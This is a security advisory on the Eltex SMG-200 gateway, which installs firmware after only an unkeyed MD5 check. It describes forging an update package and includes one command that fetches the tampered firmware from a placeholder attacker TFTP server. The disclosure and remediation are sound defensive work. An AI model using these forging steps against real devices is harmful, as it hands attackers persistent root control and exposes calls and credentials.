# Eltex SMG-200 — Firmware updates are installed after a key-less MD5 check only (no signature verification)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); CWE-345 (Insufficient Verification of Data Authenticity); CWE-354 (Improper Validation of Integrity Check Value) |
| CVSS 3.1 | 7.1 `CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` (`7.5` with `UI:N` when `AutoUpdate.update_firmware` is enabled and intercepted on-path) |
| Affected firmware | `smg200_firmware_3.20.5.4900.bin` (version 3.20.5, build 3.20.5.4900, 2023-03-03) |
| SHA-256 | `32b67b6dafa670f81dfe25f3d8c61632add47ce8eec51de2acd2a401d3e50f5b` |
| Vendor | Eltex |
| Firmware ID | B09-28 |
| Report date | 2026-12-29 |

## Summary

The Eltex SMG-200 VoIP gateway installs firmware packages without any cryptographic signature check. The only
integrity test in the update path, `/usr/local/scripts/test_firmware`, compares the MD5 of the image files with
`image/image.hash` — a value shipped inside the same package, which anyone who modifies the package recomputes.
Every entry point (networkd AutoUpdate over HTTP / HTTPS / TFTP / FTP, the CLI `firmware update` command, Web
upload, USB) feeds this script, and the package also carries the `fs/install` script that
`/etc/init.d/rc.params` executes as root at the next boot. An attacker who controls or impersonates the update
source (or hands a file to an administrator) runs arbitrary code as root and can flash a backdoored or downgraded
system. Confirmed in QEMU: the unmodified vendor firmware downloaded a modified package over TFTP, printed
`Hash correct` / `Firmware installed` and executed the attacker's line as root after the reboot, while the same
package with the vendor's `image.hash` was rejected (`Bad Hash`).

## Vulnerability Details

**Package layout.** `smg200_firmware_3.20.5.4900.bin` is `gzip(tar)` with one directory `image/`: `image.hash`
(36 B), `buildinfo`, `version` (`3.20.5`), `smg200_kernel` (ARM64 Linux image), `smg200_devtree`, `smg200_initrd`
(64-byte U-Boot legacy image header + gzip + 128 MiB ext2 rootfs; aarch64, Linux 4.4.52), `smg200_fs` (tar.gz of
`./fs/*`: application binaries, `install`, `webs.tar.gz`, `clish/*.tar.gz`) and `smg200_fs_upd` (tar.gz of `./fs_upd/*`).

**The only check is a self-referential MD5.** `/usr/local/scripts/get_firmware` — invoked by the CLI, the Web
server `webspp` and `networkd` — downloads the package to `/tmp/firmware/firmware.tar.gz` and runs
`/usr/local/scripts/test_firmware` (`get_firmware:27`). After unpacking, that script moves `image/image.hash` out
of the image directory and compares it with the MD5 of everything left:

![image](image/1.png)

`image.hash` is exactly the output of `cat buildinfo smg200_devtree smg200_fs smg200_fs_upd smg200_initrd
smg200_kernel version | md5sum` in C-locale order (reproduced from the original files:
`75f793faf961a04768cae50e5aa4ede9`). It detects corruption, not tampering: nothing is keyed and no public key,
certificate or vendor tool is involved. After `Hash correct` (line 150) the script:

* prints `Check firmware version...` but compares nothing: `check_firmware_version` (lines 81-105) returns
  immediately when the package contains the ramdisk (`test ! -e $RD`, line 84), as every SMG-200 release does —
  an old, vulnerable release can be re-installed (no anti-downgrade);
* copies `smg200_kernel`, `smg200_devtree` (+ `buildinfo`) and `smg200_initrd` to `/boot/image` on eMMC
  partition 1 (lines 173-213, 237-255) — the files U-Boot loads on the real device;
* wipes and re-fills `/tmp/fs` and `/tmp/fs_upd` (eMMC partitions 2 and 3) with the package's `fs/` and
  `fs_upd/` trees (`rm -rf $FS_MNT_POINT/*; tar -xzf $FS -C /tmp`, lines 257-271);
* prints `Firmware installed` / `Please reboot` (lines 295-296). A mismatch gives `Bad Hash`, exit code 3
  (lines 278-282).

**The installer is part of the package.** At every boot `/etc/init.d/rcS` runs `rc.params`, which executes the
staged `/tmp/fs/install` as root. It copies the application binaries (`mgapp`, `webspp`, `networkd`,
`libwebs.so`, clish, …) into the running system and runs `/bin/sh ./checkdev` and `ssh_keygen.sh`
(`fs/install:54-66, 130-149, 207-224`), so the attacker controls the deployment code too:

![image](image/2.png)

**No signature verification exists anywhere in the update path.** `poc/static_scan.py` parsed the dynamic symbol
tables and strings of all 284 ELF files of the rootfs and the application package
(`emulation_evidence/glm_run/static_scan.txt`): verification primitives (`RSA_verify`, `EVP_Verify*`,
`EVP_DigestVerify*`, `X509_verify*`, `PEM_read_PUBKEY`, …) are imported only by OpenSSL / OpenSSH / OpenLDAP
components and by `mgapp` / `cfgmngr`, where `PEM_read_PUBKEY` + `RSA_public_decrypt` belong to **license**
handling (`mgapp` 0x635e4c / 0x635ef8, among `license: …` strings; `poc/xref_pubkey.py`). `test_firmware`,
`get_firmware`, `upd_bootloader`, `/usr/bin/bootloader`, `webspp`, `networkd` and `clish` import none of them;
`md5sum` is the only integrity primitive. The ramdisk's U-Boot header carries CRC32s only (`dcrc` 0xd9ae7318 =
CRC32 of the payload), the vendor kernel's embedded config has `CONFIG_DM_VERITY`, `CONFIG_IMA`, `CONFIG_EVM`,
`CONFIG_MODULE_SIG` unset, and the vendor release itself is unsigned. U-Boot is not part of the image. The
bootloader update path uses the same scheme: `upd_bootloader:33-35` (`cat $IMAGE_DIR/* | md5sum` vs the
package's `image.hash`), then `/usr/bin/bootloader update <file>` (line 42), which writes the file raw to
`/dev/mmcblk0boot0` (strings `update FILE_PATH` 0xb67, `/dev/mmcblk0boot0` 0xaa8, `Error! File is too big` 0xa90).

**How an attacker-supplied package reaches the device (no device credentials needed):**

* `networkd` AutoUpdate (`au_*` functions) fetches the package itself through the vendor downloader — plain
  HTTP or TFTP, FTP, or HTTPS **without certificate validation**:

![image](image/3.png)

  It is driven by the `AutoUpdate` configuration (CLI `auto-update` view, Web `device_info` page) or by DHCP
  options 66/67/43 on a DHCP-configured interface (`au %u: update by DHCP`; `udhcpc` is started with
  `-Obootfile -Otftp -Ovsi`, string at 0x30480) and ends with `reboot` (0x37cd8). In the shipped
  `cfg.yaml:3175-3190` the client is enabled (`enable: yes`) while firmware and config downloads are off
  (`update_firmware: no`, `update_config: no`, `protocol: ECS`).
* CLI `firmware update tftp|ftp|http <file> <server>` and `… update_and_reboot …` (`clish/xml/root-view.xml:132-231`)
  → `get_firmware`; HTTP is a plain `wget <url>` (`get_firmware:121-145`), TFTP and FTP are clear-text too, so an
  on-path attacker can replace the package an administrator installs.
* Web UI upload `POST /jx/firmware` (`webspp` strings `/jx/firmware` 0x1d6dc4, `mkdir /tmp/firmware` 0x19e248,
  `/usr/local/scripts/test_firmware` 0x19e4c8, `reboot` 0x19e4f0): an administrator is tricked into uploading
  the attacker's file. USB: `get_firmware usb`.
* Without even the MD5 step: the shipped maintenance helpers `getapp` (`tftp -gr … && chmod 755`, default
  server 192.168.23.88, lines 20-28) and `scpapp`.

## Proof of Concept

Scripts are in `poc/` (`poc/README.md`); `poc/emu/forge.py` needs only the vendor image files:

1. Unpack `smg200_fs`, insert five lines after the shebang of `./fs/install` (three commands framed by two comments)
   that record `$(id)` into `/etc/lab_poc_marker` and `/tmp/disk/lab/proof_after_reboot.txt`, append a line to `buildinfo`, repack.
2. Recompute `image.hash` = `md5(buildinfo + smg200_devtree + smg200_fs + smg200_fs_upd + smg200_initrd +
   smg200_kernel + version)` = `cbb709481c45b4831a4147b0a76dc461`; build the outer `gzip(tar)`.
3. Build a second, identical package whose `image/image.hash` keeps the vendor value (control). Hashes:
   `emulation_evidence/glm_run/forged_packages_manifest.json`.
4. `/usr/local/scripts/get_firmware tftp smg200_firmware_tampered.bin <attacker-tftp-server>` (the command
   `networkd` runs at 0x37038 and the CLI runs for `firmware update tftp`), then reboot.

## Emulation Verification

**Level: full-system QEMU.** (aarch64 is not supported by `emu_boot_probe.py` — it stops with `ValueError: UCI
package name 'cfg.yaml' is not addressable on the uci bus` — so the VM was booted directly.) qemu-system-aarch64
10.2.1, `-machine virt,gic-version=2 -cpu cortex-a72 -accel tcg -smp 2 -m 1024M`, the **vendor** kernel
`smg200_kernel`, the **vendor** rootfs (`smg200_initrd` → `/dev/ram0`, plus one lab file `/lab-init`) and the
**vendor** init (`rcS → rc.emmc → rc.params`). The eMMC is a virtio-blk disk with four ext4 partitions aliased to
`/dev/mmcblk0p1-4`; QEMU's built-in TFTP server (`-netdev user,restrict=on,tftp=…`; guest 192.168.1.2, "attacker"
192.168.1.1) serves the forged packages. Command line: `emulation_evidence/glm_run/qemu-command.txt`. Reproduce
with `python3 -I poc/emu/extract.py <firmware> _work`, `python3 -I poc/emu/build_lab.py _work`,
`python3 -I poc/emu/vm_poc.py _work _work/out/run` (one VM, about 4 minutes).

Raw evidence: `emulation_evidence/glm_run/transcript.txt` (lab operator console), `console.log` (vendor serial
port), `hvc0.raw`, `run.json`. The vendor firmware reached its user space in 34 s (`rc.params` had installed the
application set, eth0 192.168.1.2 with the default route), then:

![image](image/4_emulation.png)

* Control, vendor `image.hash` kept: `Bad Hash`, `Tested Errors. 3`, exit code 3; `/tmp/fs/install` unchanged
  (vendor md5 `00ed9b5c…`), no `/boot/image`, download directory removed.
* PoC, `image.hash` recomputed: `Hash correct`, `Check firmware version...` (no comparison), `Save
  Kernel/DevTree/Ramdisk/Filesystem/Filesystem-upd`, `Firmware installed`, exit code 0.

![image](image/5_emulation.png)

* After the accepted update the md5 of `/boot/image/*` and `/tmp/fs/install` equal the values inside the forged
  package (`install`: `13c19f75…`); `/boot/image/buildinfo` carries the attacker's line.
* `reboot -f`: in the second boot the vendor console shows `Applying rc.params` / `Install fs...` followed by
  `B09-28-PoC: attacker code executed as [uid=0(root) gid=0(root)] from /tmp/fs/install` (`console.log:3235-3238`);
  the marker exists in `/etc` and on the data partition.

The run was repeated twice with identical results (`repeat_run_*`); all seven verdict flags in `run.json` are true. The
earlier Codex bring-up (`emulation_evidence/README_run.md`, same vendor stack) had shown the Web UI reachable
from the host (`GET /` → 302 → `/login` → 200; `webspp` 80/443, `sshd`, `telnetd` listening) but attempted no update.

| Static claim | Dynamic result |
|---|---|
| `test_firmware:145-149`: MD5 vs the package's own `image.hash`; `get_firmware tftp` path of `networkd` / CLI | confirmed: stale hash → `Bad Hash`/3, recomputed hash → `Hash correct`/0 (vendor downloader over TFTP, 70-85 s per 48 MB package under TCG) |
| lines 257-271 unpack the package's `fs/` into `/tmp/fs`; 173-255 write the boot files | confirmed: forged `install` in `/tmp/fs`; md5 of the four `/boot/image` files |
| `rc.params:5-9` runs `/tmp/fs/install` as root at boot | confirmed: `uid=0(root)` on the vendor console |
| `networkd` AutoUpdate / DHCP 66/67/43 trigger, Web `/jx/firmware`, `bootloader update` | **not exercised** (static evidence only) |

Not emulated: U-Boot and the eMMC boot — after the reboot QEMU loads the original kernel/initrd, so the replaced
boot files were verified by hash, not by booting them; board hardware is absent (`mgapp` logs `unable to
initialize hardware`, `emulation_evidence/app.txt:8`), which does not affect the update path.

## Impact

An attacker on the same network segment who can intercept or spoof the update traffic, or who provides the file
to an administrator, gains persistent full control of the gateway: kernel, ramdisk, device tree, every
application binary and the installer are replaced without any signature check, and the attacker's install
script runs as root at the next boot. This enables call recording and SIP credential theft (C:H), configuration
and call manipulation (I:H), and bricking — unrecoverable via the raw `bootloader update` path (A:H). The
missing version comparison also allows silent re-installation of old, vulnerable releases. `AC:H` and `UI:R` reflect that `AutoUpdate.update_firmware` is disabled (`no`) in the shipped `cfg.yaml`: by default
exploitation requires an administrator to initiate a `tftp`/`ftp`/`http` update while the attacker holds an on-path
position, or to upload an attacker-supplied file via the authenticated Web UI (`POST /jx/firmware`). Where
`AutoUpdate.update_firmware` is enabled, no administrator interaction is needed (`UI:N`, while on-path interception
of the unauthenticated transport remains `AC:H`, yielding `7.5` for `AV:A` or `8.1` for upstream `AV:N`).

## Suggested Remediation

1. Sign every firmware and bootloader package (e.g. an RSA/ECDSA signature over a SHA-256 manifest of
   `image/*`) and verify it in `test_firmware` / `upd_bootloader` with a vendor public key stored in the ramdisk
   before anything is written; drop the plain-MD5 acceptance. The code base already links OpenSSL and uses
   `RSA_public_decrypt` for licenses.
2. Fetch updates only over TLS with certificate validation (remove `--no-check-certificate`) or from an
   authenticated server; bind DHCP-supplied parameters (options 66/67/43) to the same signature check; remove
   the key-less `getapp` / `scpapp` helpers from production images.
3. Enforce anti-rollback in `test_firmware` (compare `version` also when a ramdisk is present) and enable a
   verified boot chain (U-Boot verified boot / signed FIT).

## References

- Firmware URL: https://data.nag.wiki/Eltex/IP-%D1%88%D0%BB%D1%8E%D0%B7%D1%8B/SMG-200/%D0%9F%D0%9E/smg200_firmware_3.20.5.4900.bin
- Firmware ID: B09-28
- Batch analysis: `analysis_batch_09/runs/B09-28/report.md` (verdict `NO_VERIFY`)

## Verification notes

Re-verified against the firmware file (read-only): package layout, `image.hash`, every line number and file offset
quoted above, the `strings` output, the ELF import scan, the kernel config and the dynamic run. Corrections to the
batch analysis report:

1. `check_firmware_version` is at `test_firmware:81-105` (skip at line 84), not 88-110 / 92-94; `Bad Hash` is at
   278-282; `/usr/bin/bootloader update` is called at `upd_bootloader:42`, not 58.
2. "Zero hits for `RSA_verify` / `EVP_Verify` / … / `PEM_read_*Pub*` in all binaries" holds only for update-path
   programs: the strings are in `libcrypto`, `libssl`, `/bin/openssl`, `ssh-keygen`, OpenLDAP tools and the Erlang
   `crypto.so`, and `mgapp` / `cfgmngr` import `PEM_read_PUBKEY` + `RSA_public_decrypt` for licenses. The verdict
   (no signature verification of updates) is unchanged.
3. New: the shipped `cfg.yaml` has `AutoUpdate.enable: yes` with `update_firmware: no` / `update_config: no` (gating of
   the DHCP 66/67/43 handler not verified). The Codex evidence proved boot and the login page only; the update PoC was
   added here. `ssh Tsinghua` is not usable inside this job (it runs on the Tsinghua server itself); work was local.
